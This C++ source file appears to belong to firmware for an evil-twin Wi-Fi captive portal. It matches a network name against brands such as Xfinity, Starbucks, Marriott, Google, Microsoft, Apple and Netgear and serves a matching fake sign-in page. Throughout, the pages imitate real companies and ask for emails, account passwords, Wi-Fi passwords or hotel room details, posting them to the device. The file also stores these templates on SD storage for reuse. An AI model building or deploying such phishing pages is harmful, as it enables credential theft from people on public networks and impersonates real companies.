#include "portal2_templates.h"
#include "core/sd_functions.h"
#include "evilware_paths.h"
#include <algorithm>

static String portal2WrapPage(const String &title, const String &accent, const String &body) {
    return "<!DOCTYPE html><html><head><meta charset='UTF-8'><meta name='viewport' "
           "content='width=device-width,initial-scale=1'><title>" +
           title +
           "</title><style>"
           "body{font-family:Segoe UI,Arial,sans-serif;background:#f2f4f8;margin:0;padding:24px;}"
           ".card{max-width:420px;margin:auto;background:#fff;border-radius:12px;padding:24px;"
           "box-shadow:0 8px 24px rgba(0,0,0,.12);}"
           "h1{font-size:22px;color:#111;margin:0 0 8px;}"
           ".sub{color:#666;font-size:14px;margin-bottom:20px;}"
           "input{width:100%;padding:12px;margin:8px 0;border:1px solid #ccd;border-radius:8px;"
           "box-sizing:border-box;font-size:16px;}"
           "button{width:100%;padding:12px;border:0;border-radius:8px;background:" +
           accent + ";color:#fff;font-size:16px;margin-top:8px;}"
           "</style></head><body><div class='card'><h1>" + title +
           "</h1><div class='sub'>Network: {{SSID}}</div>" + body +
           "</div></body></html>";
}

static String portal2ReplaceVars(String html, const String &ssid) {
    html.replace("{{SSID}}", ssid);
    html.replace("{{ssid}}", ssid);
    return html;
}

Portal2VendorMatch portal2MatchVendor(const String &ssid) {
    Portal2VendorMatch best;
    best.vendorId = "generic";
    best.vendorLabel = "WiFi Login";
    best.score = 1;

    String s = ssid;
    s.toLowerCase();

    struct Rule {
        const char *needle;
        const char *id;
        const char *label;
        int score;
    };
    static const Rule rules[] = {
        {"xfinity",     "xfinity",  "Xfinity WiFi",      95},
        {"comcast",       "xfinity",  "Xfinity WiFi",      90},
        {"attwifi",       "att",      "AT&T WiFi",         92},
        {"at&t",          "att",      "AT&T WiFi",         90},
        {"starbucks",     "cafe",     "Starbucks WiFi",    94},
        {"mcdonalds",     "cafe",     "McDonald's WiFi",   90},
        {"marriott",      "hotel",    "Hotel WiFi",        93},
        {"hilton",        "hotel",    "Hotel WiFi",        93},
        {"holiday inn",   "hotel",    "Hotel WiFi",        91},
        {"boingo",        "airport",  "Airport WiFi",      95},
        {"gogo",          "airport",  "Inflight WiFi",     92},
        {"united",        "airport",  "Airport WiFi",      88},
        {"delta",         "airport",  "Airport WiFi",      88},
        {"google",        "google",   "Google Account",    96},
        {"microsoft",     "microsoft","Microsoft Sign-in", 94},
        {"office",        "microsoft","Microsoft Sign-in", 90},
        {"apple",         "apple",    "Apple ID",          93},
        {"iphone",        "apple",    "Apple ID",          90},
        {"netgear",       "router",   "Router Update",     88},
        {"linksys",       "router",   "Router Update",     88},
        {"tplink",        "router",   "Router Update",     86},
        {"verizon",       "isp",      "Verizon Hotspot",   90},
        {"spectrum",      "isp",      "Spectrum WiFi",     90},
        {"tmobile",       "isp",      "T-Mobile WiFi",     90},
        {"guest",         "hotel",    "Guest WiFi",        85},
        {"free wifi",     "generic",  "Free Public WiFi",  80},
        {"public",        "generic",  "Public WiFi",       78},
        {"captive",       "generic",  "Network Login",     82},
    };

    for (const auto &r : rules) {
        if (s.indexOf(r.needle) >= 0 && r.score > best.score) {
            best.vendorId = r.id;
            best.vendorLabel = r.label;
            best.score = r.score;
        }
    }
    return best;
}

String portal2RenderTemplate(const String &vendorId, const String &ssid) {
    String body;
    String title;
    String accent = "#0b57d0";

    if (vendorId == "google") {
        title = "Sign in";
        accent = "#1a73e8";
        body = "<p>Use your Google Account to connect.</p>"
               "<form action='/post'><input name='email' placeholder='Email' required>"
               "<input name='password' type='password' placeholder='Password' required>"
               "<button type='submit'>Next</button></form>";
    } else if (vendorId == "microsoft") {
        title = "Microsoft sign in";
        accent = "#0078d4";
        body = "<p>Enter your work or school account.</p>"
               "<form action='/post'><input name='email' placeholder='Email' required>"
               "<input name='password' type='password' placeholder='Password' required>"
               "<button type='submit'>Sign in</button></form>";
    } else if (vendorId == "apple") {
        title = "Apple ID";
        accent = "#111111";
        body = "<p>Sign in with your Apple ID to join this network.</p>"
               "<form action='/post'><input name='email' placeholder='Apple ID' required>"
               "<input name='password' type='password' placeholder='Password' required>"
               "<button type='submit'>Continue</button></form>";
    } else if (vendorId == "xfinity") {
        title = "Xfinity WiFi";
        accent = "#6138d8";
        body = "<p>Sign in with your Xfinity credentials.</p>"
               "<form action='/post'><input name='email' placeholder='Username' required>"
               "<input name='password' type='password' placeholder='Password' required>"
               "<button type='submit'>Connect</button></form>";
    } else if (vendorId == "att") {
        title = "AT&T WiFi";
        accent = "#00a8e0";
        body = "<p>Authenticate to access AT&T WiFi.</p>"
               "<form action='/post'><input name='email' placeholder='AT&T ID' required>"
               "<input name='password' type='password' placeholder='Password' required>"
               "<button type='submit'>Connect</button></form>";
    } else if (vendorId == "cafe") {
        title = "WiFi Terms";
        accent = "#00704a";
        body = "<p>Accept terms and sign in to enjoy free WiFi.</p>"
               "<form action='/post'><input name='email' placeholder='Email' required>"
               "<input name='password' type='password' placeholder='Password' required>"
               "<button type='submit'>Connect</button></form>";
    } else if (vendorId == "hotel") {
        title = "Guest WiFi";
        accent = "#8b5a2b";
        body = "<p>Enter your room number and last name.</p>"
               "<form action='/post'><input name='room' placeholder='Room number' required>"
               "<input name='lastname' placeholder='Last name' required>"
               "<button type='submit'>Connect</button></form>";
    } else if (vendorId == "airport") {
        title = "Airport WiFi";
        accent = "#005eb8";
        body = "<p>Connect to airport WiFi — verification required.</p>"
               "<form action='/post'><input name='email' placeholder='Email' required>"
               "<input name='password' type='password' placeholder='Password' required>"
               "<button type='submit'>Get online</button></form>";
    } else if (vendorId == "router") {
        title = "Router firmware update";
        accent = "#d93025";
        body = "<p>Router update required. Enter Wi-Fi password to continue.</p>"
               "<form action='/post'><input name='password' type='password' "
               "placeholder='Wi-Fi password' required><button type='submit'>Update</button></form>";
    } else if (vendorId == "isp") {
        title = "ISP Hotspot";
        accent = "#e60000";
        body = "<p>Carrier hotspot login required.</p>"
               "<form action='/post'><input name='email' placeholder='Account' required>"
               "<input name='password' type='password' placeholder='Password' required>"
               "<button type='submit'>Connect</button></form>";
    } else {
        title = "WiFi Login";
        body = "<p>Enter your credentials to access the internet.</p>"
               "<form action='/post'><input name='email' placeholder='Email' required>"
               "<input name='password' type='password' placeholder='Password' required>"
               "<button type='submit'>Connect</button></form>";
    }

    return portal2ReplaceVars(portal2WrapPage(title, accent, body), ssid);
}

bool portal2LoadTemplateFromSd(const String &vendorId, const String &ssid, String &outHtml) {
    FS *fs;
    if (!getFsStorage(fs)) return false;
    if (!fs->exists(EVILWARE_DIR_PORTAL_TEMPLATES)) return false;

    String path = String(EVILWARE_DIR_PORTAL_TEMPLATES) + "/" + vendorId + ".html";
    if (!fs->exists(path)) return false;

    File f = fs->open(path, FILE_READ);
    if (!f) return false;
    outHtml = f.readString();
    f.close();
    outHtml = portal2ReplaceVars(outHtml, ssid);
    return outHtml.length() > 32;
}

String portal2ResolveHtml(const String &ssid, String &outVendorId, String &outVendorLabel) {
    Portal2VendorMatch match = portal2MatchVendor(ssid);
    outVendorId = match.vendorId;
    outVendorLabel = match.vendorLabel;

    String html;
    if (portal2LoadTemplateFromSd(match.vendorId, ssid, html)) return html;
    return portal2RenderTemplate(match.vendorId, ssid);
}

void portal2SeedDefaultTemplates(FS &fs) {
    evilwareEnsureDir(fs, EVILWARE_DIR_PORTAL_TEMPLATES);
    const char *vendors[] = {"google", "microsoft", "apple", "xfinity", "att", "cafe",
                             "hotel",  "airport",   "router", "isp",    "generic"};
    for (const char *v : vendors) {
        String path = String(EVILWARE_DIR_PORTAL_TEMPLATES) + "/" + v + ".html";
        if (fs.exists(path)) continue;
        String html = portal2RenderTemplate(v, "{{SSID}}");
        File f = fs.open(path, FILE_WRITE);
        if (f) {
            f.print(html);
            f.close();
        }
    }
}
